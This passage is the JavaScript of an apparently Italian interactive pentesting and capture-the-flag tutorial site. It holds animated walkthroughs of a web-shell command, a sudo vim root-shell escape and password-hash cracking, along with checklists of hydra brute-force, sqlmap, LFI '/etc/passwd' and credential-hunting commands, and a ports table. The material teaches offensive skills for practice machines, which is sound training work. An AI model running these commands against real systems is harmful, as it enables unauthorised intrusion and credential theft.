    q('#ch-cmd').textContent = 'http://IP/uploads/sh.php?cmd=id → sei www-data';
    q('#ch-flag').textContent = 'user.txt · sudo -l / SUID / GTFOBins → root → root.txt';
    setLev('Fuori dalla macchina', '');
    setCap('Dal servizio alla shell di root, otto gradini. Premi «Avanti».'); upd();
  }
  nextBtn.onclick = next;
  q('#' + cfg.id + '-all').onclick = all;
  q('#' + cfg.id + '-reset').onclick = reset;
  ['sfx', 'narr'].forEach(k => {
    const b = q('#' + cfg.id + '-' + k);
    const set = () => b.setAttribute('aria-pressed', AUDIO[k] ? 'true' : 'false');
    set();
    b.onclick = () => { AUDIO[k] = !AUDIO[k]; try { localStorage.setItem('rac-' + k, AUDIO[k] ? '1' : '0'); } catch(e) {} if (!AUDIO[k] && k !== 'sfx') AUDIO.stop(); if (AUDIO[k] && k === 'sfx') AUDIO.pop(); set(); };
  });
  reset();
  return () => { run++; AUDIO.stop(); };
}

function mountEscala(stage, cfg){
  let run = 0, busy = false, i = 0;
  stage.innerHTML = `
  <div class="esclev" id="es-lev">Accesso: nessuno</div>
  <div id="es-rows">
    <div class="snfrow" data-r="scan"><div class="l">1 · nmap -sV -p-</div><div class="v">le porte tutte: SSH non è sulla 22, è sulla 2222</div></div>
    <div class="snfrow" data-r="exploit"><div class="l">2 · searchsploit</div><div class="v">exploit del servizio → nome utente e password</div></div>
    <div class="snfrow" data-r="ssh"><div class="l">3 · ssh paolo@IP -p 2222</div><div class="v">sei dentro, ma come utente normale (poco potere)</div></div>
    <div class="snfrow" data-r="sudo"><div class="l">4 · sudo -l</div><div class="v">(root) /usr/bin/vim — paolo può lanciare vim come root</div></div>
    <div class="snfrow" data-r="esc"><div class="l">5 · sudo /usr/bin/vim  →  :!/bin/bash</div><div class="v">vim parte da root e apre una shell: la shell eredita root</div></div>
    <div class="snfrow" data-r="root"><div class="l">6 · whoami</div><div class="v" id="es-flag">— premi Avanti —</div></div>
  </div>
  <p class="cap"></p>
  <div class="bar">
    <button class="ctl primary" id="${cfg.id}-next">Avanti</button>
    <button class="ctl" id="${cfg.id}-all">Guarda tutto</button>
    <button class="ctl" id="${cfg.id}-reset">Ricomincia</button>
    <span class="count"></span>
  </div>
  <div class="bar audio">
    <span class="lab">Audio</span>
    <button class="ctl tog" id="${cfg.id}-sfx">Effetti sonori</button>
    <button class="ctl tog" id="${cfg.id}-narr">Narratore</button>
  </div>`;
  const q = s => stage.querySelector(s);
  const cap = q('.cap'), cnt = q('.count'), nextBtn = q('#' + cfg.id + '-next'), lev = q('#es-lev');
  const wait = ms => new Promise(r => setTimeout(r, reduce ? Math.min(ms, 250) : ms));
  const setCap = t => { cap.textContent = t; AUDIO.narrate(t); };
  const on = r => { const e = q('[data-r="' + r + '"]'); if (e) e.classList.add('on'); AUDIO.pop(); };
  const setLev = (t, cls) => { lev.textContent = t; lev.className = 'esclev' + (cls ? ' ' + cls : ''); };
  const steps = [
    async () => { setCap('Obiettivo: partire da zero e arrivare a root, un gradino alla volta. È la «scala dei privilegi». Premi Avanti.'); },
    async () => { setCap('Gradino 1 — ricognizione. nmap guarda TUTTE le porte (-p-), non solo le solite. Sorpresa: SSH non è sulla 22, l\'admin l\'ha spostato sulla 2222 per confondere le scansioni automatiche.'); on('scan'); },
    async () => { setCap('Gradino 2 — exploit. Con searchsploit trovi un exploit per il servizio e la sua versione; lanciandolo ottieni un nome utente e una password.'); on('exploit'); },
    async () => { setCap('Gradino 3 — accesso. Entri via SSH ricordando la porta giusta: ssh paolo@IP -p 2222. Ora sei dentro, ma sei solo «paolo», un utente normale: non puoi leggere i file di root.'); on('ssh'); setLev('Accesso: utente paolo', 'user'); },
    async () => { setCap('Gradino 4 — il primo comando SEMPRE: sudo -l. Mostra cosa puoi eseguire come root. Qui dice che paolo può lanciare /usr/bin/vim come root. Questa riga è la tua via di fuga verso l\'alto.'); on('sudo'); },
    async () => { setCap('Gradino 5 — l\'evasione. Lanci sudo /usr/bin/vim: vim parte coi poteri di root. Da dentro vim scrivi :!/bin/bash e vim apre una shell — che eredita root. Non conta cosa fa il programma, ma che abbia un modo per «evadere» verso una shell. Il sito GTFOBins elenca per ogni programma il comando esatto.'); on('esc'); },
    async () => { setCap('Gradino 6 — sei root. whoami risponde «root». Ora leggi la flag: cat /root/root.txt. Da utente normale a amministratore, sfruttando un solo permesso mal configurato. Vale sempre: solo su macchine palestra o bersagli autorizzati.'); on('root'); q('#es-flag').textContent = 'root  →  cat /root/root.txt  →  THM{...}'; q('[data-r="root"]').classList.add('clear'); setLev('Accesso: ROOT ✓', 'root'); }
  ];
  const upd = () => { cnt.textContent = 'Passo ' + i + ' di ' + steps.length; nextBtn.textContent = i >= steps.length ? 'Fine' : 'Avanti'; };
  async function next(){ if (busy || i >= steps.length) return; busy = true; const id = run; await steps[i](); await AUDIO.idle(); if (id !== run) return; i++; busy = false; upd(); }
  async function all(){ if (busy) return; if (i >= steps.length) reset(); const id = run; while (i < steps.length && id === run) { await next(); await wait(1500); } }
  function reset(){
    AUDIO.stop(); run++; busy = false; i = 0;
    stage.querySelectorAll('.snfrow').forEach(e => e.classList.remove('on','clear'));
    q('#es-flag').textContent = '— premi Avanti —';
    setLev('Accesso: nessuno', '');
    setCap('La scala dei privilegi: da nessun accesso fino a root. Premi «Avanti».'); upd();
  }
  nextBtn.onclick = next;
  q('#' + cfg.id + '-all').onclick = all;
  q('#' + cfg.id + '-reset').onclick = reset;
  ['sfx', 'narr'].forEach(k => {
    const b = q('#' + cfg.id + '-' + k);
    const set = () => b.setAttribute('aria-pressed', AUDIO[k] ? 'true' : 'false');
    set();
    b.onclick = () => { AUDIO[k] = !AUDIO[k]; try { localStorage.setItem('rac-' + k, AUDIO[k] ? '1' : '0'); } catch(e) {} if (!AUDIO[k] && k !== 'sfx') AUDIO.stop(); if (AUDIO[k] && k === 'sfx') AUDIO.pop(); set(); };
  });
  reset();
  return () => { run++; AUDIO.stop(); };
}

function mountCrack(stage, cfg){
  let run = 0, busy = false, i = 0;
  const H_PLAIN = '1cb6b94e407ca65e6ef56f2a9efc7abb';
  const H_SALT  = '42ef29b71e9acfc27876ea776768b9c4';
  stage.innerHTML = `
  <div class="esclev" id="ck-badge">Una password e il suo hash</div>
  <div id="ck-rows">
    <div class="snfrow" data-r="pw"><div class="l">Password scelta dall’utente</div><div class="v">estate2024</div></div>
    <div class="snfrow" data-r="hash"><div class="l" id="ck-hl">Hash salvato dal sito (MD5)</div><div class="v" id="ck-hash">— premi Avanti —</div></div>
    <div class="snfrow" data-r="table"><div class="l" id="ck-tl">CrackStation · tabella già pronta</div><div class="v" id="ck-table">miliardi di coppie password → hash, precalcolate</div></div>
    <div class="snfrow" data-r="res"><div class="l">Risultato</div><div class="v" id="ck-res">—</div></div>
  </div>
  <p class="cap"></p>
  <div class="bar">
    <button class="ctl primary" id="${cfg.id}-next">Avanti</button>
    <button class="ctl" id="${cfg.id}-all">Guarda tutto</button>
    <button class="ctl" id="${cfg.id}-reset">Ricomincia</button>
    <span class="count"></span>
  </div>
  <div class="bar audio">
    <span class="lab">Audio</span>
    <button class="ctl tog" id="${cfg.id}-sfx">Effetti sonori</button>
    <button class="ctl tog" id="${cfg.id}-narr">Narratore</button>
  </div>`;
  const q = s => stage.querySelector(s);
  const cap = q('.cap'), cnt = q('.count'), nextBtn = q('#' + cfg.id + '-next'), badge = q('#ck-badge');
  const wait = ms => new Promise(r => setTimeout(r, reduce ? Math.min(ms, 250) : ms));
  const setCap = t => { cap.textContent = t; AUDIO.narrate(t); };
  const on = r => { const e = q('[data-r="' + r + '"]'); if (e) e.classList.add('on'); AUDIO.pop(); };
  const row = r => q('[data-r="' + r + '"]');
  const setBadge = (t, cls) => { badge.textContent = t; badge.className = 'esclev' + (cls ? ' ' + cls : ''); };
  const steps = [
    async () => { setCap('Un hash è a senso unico: dalla password ottieni l’hash in un attimo, ma dall’hash NON torni indietro con la matematica. Allora come si “cracca”? Premi Avanti.'); },
    async () => { setCap('L’utente sceglie una password: estate2024. Il sito non la salva così: salva il suo hash.'); on('pw'); },
    async () => { setCap('Ecco l’hash MD5 di estate2024. È questo che finisce nel database del sito. Se lo rubi, hai l’hash, non la password.'); on('hash'); q('#ck-hash').textContent = H_PLAIN; },
    async () => { setCap('CrackStation non inverte la matematica: ha già calcolato in anticipo l’hash di miliardi di password comuni e li tiene in una tabella gigante. Cerca il TUO hash nella colonna degli hash.'); on('table'); },
    async () => { setCap('Trovato! Quell’hash è in tabella, sulla riga di estate2024. Tempo: istantaneo. Questo è il LOOKUP: non prova nulla, legge una risposta già pronta.'); on('res'); q('#ck-res').textContent = 'TROVATA in tabella: estate2024  (istantaneo)'; row('res').classList.add('clear'); setBadge('Lookup: trovata! ✓', 'root'); },
    async () => { setCap('Ora la difesa: il sito aggiunge un SALE, una stringa casuale diversa per ogni utente (qui “x7k2”), e calcola l’hash di estate2024x7k2. L’hash cambia completamente.'); setBadge('Ora con il SALE', 'user'); q('#ck-hl').textContent = 'Hash CON sale (estate2024 + x7k2)'; q('#ck-hash').textContent = H_SALT; row('res').classList.remove('clear'); q('#ck-res').textContent = '—'; },
    async () => { setCap('Rifai il lookup: questo hash salato NON è nella tabella precalcolata (nessuno aveva previsto proprio quel sale). CrackStation non trova niente. Il sale rende inutili le tabelle già pronte.'); q('#ck-res').textContent = 'hash salato NON in tabella → nessun risultato'; row('res').classList.add('enc'); setBadge('Lookup: fallita ✗', ''); },
    async () => {
      setCap('Resta la forza bruta IN LOCALE: john o hashcat prendono una wordlist (rockyou) e, per ogni parola, calcolano hash(parola + sale) e lo confrontano. Provano, provano, provano…');
      q('#ck-tl').textContent = 'john / hashcat · forza bruta in locale';
      q('#ck-table').textContent = 'per ogni parola di rockyou: hash(parola + x7k2) = ?';
      row('res').classList.remove('enc');
      const id = run;
      const tries = ['123456', 'password', 'juventus', 'estate2023', 'estate2024  ✓'];
      for (const tword of tries) {
        if (id !== run) return;
        q('#ck-res').textContent = 'provo: ' + tword;
        AUDIO.pop();
        await wait(650);
      }
      if (id !== run) return;
      row('res').classList.add('clear'); setBadge('Forza bruta: trovata (più lenta)', 'root');
    },
    async () => { setCap('La lezione: il LOOKUP (CrackStation) è istantaneo ma funziona solo su hash di password comuni e SENZA sale. La FORZA BRUTA (john/hashcat) gestisce anche il sale, ma è più lenta e funziona solo se la password è nella wordlist. Il sale non rende impossibile il cracking: rende inutili le scorciatoie.'); }
  ];
  const upd = () => { cnt.textContent = 'Passo ' + i + ' di ' + steps.length; nextBtn.textContent = i >= steps.length ? 'Fine' : 'Avanti'; };
  async function next(){ if (busy || i >= steps.length) return; busy = true; const id = run; await steps[i](); await AUDIO.idle(); if (id !== run) return; i++; busy = false; upd(); }
  async function all(){ if (busy) return; if (i >= steps.length) reset(); const id = run; while (i < steps.length && id === run) { await next(); await wait(1400); } }
  function reset(){
    AUDIO.stop(); run++; busy = false; i = 0;
    stage.querySelectorAll('.snfrow').forEach(e => e.classList.remove('on','enc','clear'));
    q('#ck-hl').textContent = 'Hash salvato dal sito (MD5)';
    q('#ck-hash').textContent = '— premi Avanti —';
    q('#ck-tl').textContent = 'CrackStation · tabella già pronta';
    q('#ck-table').textContent = 'miliardi di coppie password → hash, precalcolate';
    q('#ck-res').textContent = '—';
    setBadge('Una password e il suo hash', '');
    setCap('Come si “cracca” un hash se è a senso unico? Due strade: lookup e forza bruta. Premi «Avanti».'); upd();
  }
  nextBtn.onclick = next;
  q('#' + cfg.id + '-all').onclick = all;
  q('#' + cfg.id + '-reset').onclick = reset;
  ['sfx', 'narr'].forEach(k => {
    const b = q('#' + cfg.id + '-' + k);
    const set = () => b.setAttribute('aria-pressed', AUDIO[k] ? 'true' : 'false');
    set();
    b.onclick = () => { AUDIO[k] = !AUDIO[k]; try { localStorage.setItem('rac-' + k, AUDIO[k] ? '1' : '0'); } catch(e) {} if (!AUDIO[k] && k !== 'sfx') AUDIO.stop(); if (AUDIO[k] && k === 'sfx') AUDIO.pop(); set(); };
  });
  reset();
  return () => { run++; AUDIO.stop(); };
}

const CHECKLIST = [
  {g:'1 · Ricognizione', items:[
    ['Scansione veloce di tutte le porte','rustscan -a IP -- -sV'],
    ['In alternativa, scansione con nmap','nmap -sV -p- IP'],
    ['Annota porte aperte e servizi (usa la scheda Porte)',''],
  ]},
  {g:'2 · Enumerazione per servizio', items:[
    ['Web (80/443): aprilo nel browser e guarda il codice sorgente','curl -I http://IP'],
    ['Web: cerca pagine e cartelle nascoste','gobuster dir -u http://IP -w <wordlist>'],
    ['FTP (21): prova l’accesso anonymous','ftp IP'],
    ['SMB (445): elenca le condivisioni','smbclient -L //IP/'],
    ['Posta (25/110/143/587): di solito è hMailServer o simili. Prima ti serve un nome utente, poi provi la password sulla casella','hydra -L utenti.txt -P rockyou.txt pop3://IP'],
    ['Altre porte: leggi il banner','nc IP <porta>'],
  ]},
  {g:'3 · Raccogli gli indizi', items:[
    ['Cerca nomi utente, password, file strani',''],
    ['Fai una lista di possibili utenti dai nomi trovati (debby, d.wright, dwright…) e salvala in un file','nano utenti.txt'],
    ['I nomi della sfida sono suggerimenti su DOVE cercare',''],
    ['Rileggi le task: il flag è spesso un output già visto',''],
  ]},
  {g:'4 · Accesso', items:[
    ['Linux: entra con le credenziali trovate','ssh utente@IP'],
    ['Windows (5985 WinRM): entra da remoto','evil-winrm -i IP -u utente -p password'],
    ['Windows (3389 RDP): desktop remoto','xfreerdp /u:utente /p:password /v:IP'],
    ['Una password trovata vale ovunque: riprovala su SSH, SMB, posta, WinRM',''],
    ['Chi sei e cosa puoi fare','whoami ; id ; sudo -l'],
  ]},
  {g:'5 · Trova i flag', items:[
    ['Cerca per nome','find / -name "*flag*" 2>/dev/null'],
    ['Cerca il formato del flag','grep -ri "THM{" / 2>/dev/null'],
    ['Guarda le cartelle personali','ls -la /home /root'],
  ]},
  {g:'Se sei bloccato', items:[
    ['Torna alla fase 2: c’è una porta non enumerata a fondo',''],
    ['Leggi un writeup per capire il passaggio mancante, poi rifallo da solo',''],
  ]},
];

function mountChecklist(stage, cfg){
  const DATA = cfg.data || CHECKLIST;
  const STORE = cfg.store || 'rac-checklist';
  const NOTE = cfg.note || 'Solo su macchine tue o palestra (.thm, Hack The Box). Le spunte restano salvate su questo dispositivo.';
  const RESET = cfg.resetLabel || 'Nuova macchina';
  const esc = s => s.replace(/[&<>]/g, c => ({'&':'&amp;','<':'&lt;','>':'&gt;'}[c]));
  let total = 0;
  DATA.forEach(sec => total += sec.items.length);
  let saved = {};
  try { saved = JSON.parse(localStorage.getItem(STORE) || '{}'); } catch(e) {}
  let html = `<div class="ckbar"><span class="ckprog" id="ck-prog"></span><span class="ckfill"><i id="ck-fill"></i></span><button class="ctl" id="ck-reset">${esc(RESET)}</button></div>
  <p class="cknote">${esc(NOTE)}</p>`;
  DATA.forEach((sec, gi) => {
    html += '<div class="ckgroup">' + esc(sec.g) + '</div>';
    sec.items.forEach((it, ii) => {
      const id = 'ck-' + gi + '-' + ii, on = !!saved[id];
      html += '<label class="ckitem' + (on ? ' done' : '') + '" for="' + id + '"><input type="checkbox" id="' + id + '"' + (on ? ' checked' : '') + '>'
        + '<span><span class="tx">' + esc(it[0]) + '</span>' + (it[1] ? '<span class="cmd2">' + esc(it[1]) + '</span>' : '') + '</span></label>';
    });
  });
  stage.innerHTML = html;
  const prog = stage.querySelector('#ck-prog'), fill = stage.querySelector('#ck-fill');
  function refresh(){
    let done = 0;
    stage.querySelectorAll('.ckitem input').forEach(c => { if (c.checked) done++; });
    prog.textContent = done + ' / ' + total + ' fatti';
    fill.style.width = Math.round(done / total * 100) + '%';
  }
  function save(){
    const o = {};
    stage.querySelectorAll('.ckitem input').forEach(c => { if (c.checked) o[c.id] = 1; });
    try { localStorage.setItem(STORE, JSON.stringify(o)); } catch(e) {}
  }
  stage.querySelectorAll('.ckitem input').forEach(c => c.addEventListener('change', () => {
    c.closest('.ckitem').classList.toggle('done', c.checked);
    refresh(); save();
  }));
  stage.querySelector('#ck-reset').onclick = () => {
    stage.querySelectorAll('.ckitem input').forEach(c => { c.checked = false; c.closest('.ckitem').classList.remove('done'); });
    try { localStorage.removeItem(STORE); } catch(e) {}
    refresh();
  };
  refresh();
  return () => {};
}

// Exploitation: tabella «cosa ho trovato → quale strumento uso». Non è una sequenza, è una mappa di scelte.
const EXPLOIT_MAP = [
  {g:'Servizi di rete', rows:[
    ['FTP (21) aperto', 'ftp', 'ftp IP · prova il login anonymous, poi get dei file'],
    ['SSH (22) + un nome utente', 'hydra', 'hydra -l utente -P rockyou.txt ssh://IP'],
    ['SMB (445) aperto', 'smbclient · enum4linux', 'smbclient -L //IP/ -N · enum4linux -a IP'],
    ['Database (3306 / 5432) + credenziali', 'mysql · psql', 'mysql -u utente -p -h IP'],
    ['RDP (3389) + credenziali', 'xfreerdp', 'xfreerdp /u:utente /p:pass /v:IP'],
  ]},
  {g:'Web (80 / 443)', rows:[
    ['Un sito', 'browser · gobuster', 'guarda il sorgente · gobuster dir -u http://IP -w <wordlist>'],
    ['Server web da sondare in fretta', 'nikto', 'nikto -h http://IP'],
    ['Un form di login', 'hydra · Burp', 'hydra ... http-post-form · oppure Intruder in Burp'],
    ['Un campo che finisce in una query', 'sqlmap', "sqlmap -u 'http://IP/p?id=1'  (SQL injection)"],
    ['Un parametro che apre file (?page=)', 'a mano (LFI)', 'prova ?page=/etc/passwd'],
  ]},
  {g:'Versioni, hash e chiavi', rows:[
    ['Servizio CON versione precisa (nmap -sV)', 'searchsploit', 'searchsploit nome versione → exploit già pronto'],
    ['Un hash di password', 'john · hashcat', 'john --wordlist=/usr/share/wordlists/rockyou.txt hash.txt'],
    ['Una chiave SSH con passphrase', 'ssh2john + john', 'ssh2john id_rsa > h.txt ; john ... h.txt'],
    ['Credenziali trovate da qualche parte', 'riprovale ovunque', 'password reuse: provale su SSH, SMB, web e database'],
  ]},
];

function mountExploitMap(stage, cfg){
  const esc = s => s.replace(/[&<>]/g, c => ({'&':'&amp;','<':'&lt;','>':'&gt;'}[c]));
  let html = `<p class="cknote">L'exploitation non è una lista da seguire in ordine come l'enumerazione: parti da COSA hai trovato e scegli lo strumento giusto. Sempre e solo su macchine tue o palestra.</p>
  <div class="xhead"><span>Ho trovato…</span><span>…uso questo</span></div>`;
  EXPLOIT_MAP.forEach(sec => {
    html += '<div class="ckgroup">' + esc(sec.g) + '</div>';
    sec.rows.forEach(r => {
      html += '<div class="xrow"><div class="f">' + esc(r[0]) + '</div>'
        + '<div><span class="t">' + esc(r[1]) + '</span>'
        + (r[2] ? '<span class="c">' + esc(r[2]) + '</span>' : '') + '</div></div>';
    });
  });
  stage.innerHTML = html;
  return () => {};
}

// Checklist di privilege escalation: i primi controlli, da spuntare una volta dentro come utente.
const ESCALATION_CHECK = [
  {g:'1 · Chi sono (orientarsi)', items:[
    ['Utente, gruppi e privilegi','whoami ; id'],
    ['Sistema e versione del kernel','uname -a ; hostname'],
    ['IL primo controllo: cosa posso lanciare come root','sudo -l'],
  ]},
  {g:'2 · Permessi mal configurati', items:[
    ['File SUID (girano come il proprietario, spesso root)','find / -perm -4000 -type f 2>/dev/null'],
    ['Capabilities assegnate ai binari','getcap -r / 2>/dev/null'],
    ['Per ogni binario sospetto, cerca la mossa su GTFOBins',''],
  ]},
  {g:'3 · Automatismi (cron)', items:[
    ['Lavori schedulati di sistema','cat /etc/crontab ; ls -la /etc/cron.*'],
    ['Script lanciati da root che puoi modificare',''],
  ]},
  {g:'4 · Segreti sparsi nel sistema', items:[
    ['Password e chiavi nei file e nella cronologia','cat ~/.bash_history ; grep -ri pass /var/www 2>/dev/null'],
    ['File scrivibili che non dovrebbero esserlo','find / -writable -type f 2>/dev/null'],
  ]},
  {g:'Se sei bloccato', items:[
    ['Lancia uno script automatico e leggi le righe evidenziate','./linpeas.sh'],
    ['Confronta kernel e versioni con searchsploit','searchsploit linux kernel <versione>'],
  ]},
];

const PORTS = [
  {p:'20 / 21', s:'FTP', t:'TCP', n:'Trasferimento file, in chiaro.', risk:1},
  {p:'22', s:'SSH / SFTP', t:'TCP', n:'Terminale remoto cifrato. Ha sostituito Telnet.'},
  {p:'23', s:'Telnet', t:'TCP', n:'Terminale remoto in chiaro.', risk:1},
  {p:'25', s:'SMTP', t:'TCP', n:'Invio email tra server.'},
  {p:'53', s:'DNS', t:'UDP / TCP', n:'Dal nome all’IP. L’unico UDP della lista base.'},
  {p:'67 / 68', s:'DHCP', t:'UDP', n:'Assegna gli IP in automatico (il DORA).'},
  {p:'80', s:'HTTP', t:'TCP', n:'Web in chiaro.', risk:1},
  {p:'110', s:'POP3', t:'TCP', n:'Scarica la posta sul dispositivo, in chiaro.', risk:1},
  {p:'143', s:'IMAP', t:'TCP', n:'Legge la posta sincronizzata sul server, in chiaro.'},
  {p:'161', s:'SNMP', t:'UDP', n:'Monitoraggio di dispositivi di rete.'},
  {p:'443', s:'HTTPS', t:'TCP', n:'Web cifrato con TLS.'},
  {p:'445', s:'SMB', t:'TCP', n:'Condivisione file Windows. Bersaglio classico.', risk:1},
  {p:'465', s:'SMTPS', t:'TCP', n:'SMTP cifrato (versione più vecchia).'},
  {p:'587', s:'SMTP submission', t:'TCP', n:'Invio email dal client, con login e TLS.'},
  {p:'993', s:'IMAPS', t:'TCP', n:'IMAP cifrato.'},
  {p:'995', s:'POP3S', t:'TCP', n:'POP3 cifrato.'},
  {p:'3306', s:'MySQL', t:'TCP', n:'Database MySQL / MariaDB.'},
  {p:'3389', s:'RDP', t:'TCP', n:'Desktop remoto di Windows. Molto attaccato.', risk:1},
  {p:'5432', s:'PostgreSQL', t:'TCP', n:'Database PostgreSQL.'},
  {p:'5985 / 5986', s:'WinRM', t:'TCP', n:'Gestione remota Windows (Invoke-Command).'},
  {p:'135', s:'RPC', t:'TCP', n:'RPC Endpoint Mapper su Windows: molto enumerato, spesso filtrato.'},
  {p:'873', s:'rsync', t:'TCP', n:'Sincronizzazione file: a volte accessibile senza password.'},
  {p:'6379', s:'Redis', t:'TCP', n:'Database in memoria: se senza password, accesso diretto.'},
  {p:'7680', s:'WUDO', t:'TCP', n:'Windows Update Delivery Optimization (peer-to-peer tra PC).'},
  {p:'8000', s:'HTTP-alt', t:'TCP', n:'Web alternativo/di sviluppo (server Python, pannelli).'},
  {p:'27017', s:'MongoDB', t:'TCP', n:'Database NoSQL: se esposto senza auth, dati leggibili.'}
];

function mountPorts(stage, cfg){
  const esc = s => s.replace(/[&<>]/g, c => ({'&':'&amp;','<':'&lt;','>':'&gt;'}[c]));
  const hi = (s, q) => { s = esc(s); if (!q) return s; const re = new RegExp('(' + q.replace(/[.*+?^${}()|[\]\\]/g, '\\$&') + ')', 'ig'); return s.replace(re, '<mark>$1</mark>'); };
  stage.innerHTML = `<div class="cmdbar">
    <input id="pt-q" type="search" placeholder="Cerca una porta o un servizio… (es. 443, posta, cifrato)" aria-label="Cerca porta">
    <span class="cmdcount" id="pt-count"></span>
  </div>
  <p class="lab" style="margin:0 0 4px">${PORTS.length} porte comuni. Il bollino rosso segnala i servizi in chiaro o molto attaccati.</p>
  <div id="pt-list"></div>`;
  const q = stage.querySelector('#pt-q'), list = stage.querySelector('#pt-list'), count = stage.querySelector('#pt-count');
  function draw(){
    const term = q.value.trim().toLowerCase();
    const found = PORTS.filter(x => !term || (x.p + ' ' + x.s + ' ' + x.t + ' ' + x.n).toLowerCase().includes(term));
    count.textContent = term ? found.length + ' trovate' : PORTS.length + ' in totale';
    if (!found.length) { list.innerHTML = '<p class="cmdempty">Nessuna porta trovata per “' + esc(term) + '”.</p>'; return; }
    list.innerHTML = found.map(x => '<div class="cmd"><span class="n">' + hi(x.p, term) + '</span> '
      + '<span style="font-family:var(--f-display);font-weight:600;font-size:16px">' + hi(x.s, term) + '</span> '
      + '<span style="font-family:var(--f-mono);font-size:12px;color:var(--muted)">' + hi(x.t, term) + '</span>'
      + (x.risk ? ' <span style="font-size:11px;color:#D85A30;border:1px solid #D85A30;border-radius:4px;padding:0 5px;vertical-align:1px">in chiaro / a rischio</span>' : '')
      + '<p class="d">' + hi(x.n, term) + '</p></div>').join('');
  }
  q.addEventListener('input', draw);
  draw();
  return () => {};
}

const LAN_ZONES = [
  {x:20, w:305, color:'#378ADD', label:'Rete 1 · 192.168.1.0/24'},
  {x:355, w:305, color:'#1D9E75', label:'Rete 2 · 192.168.2.0/24'}
];
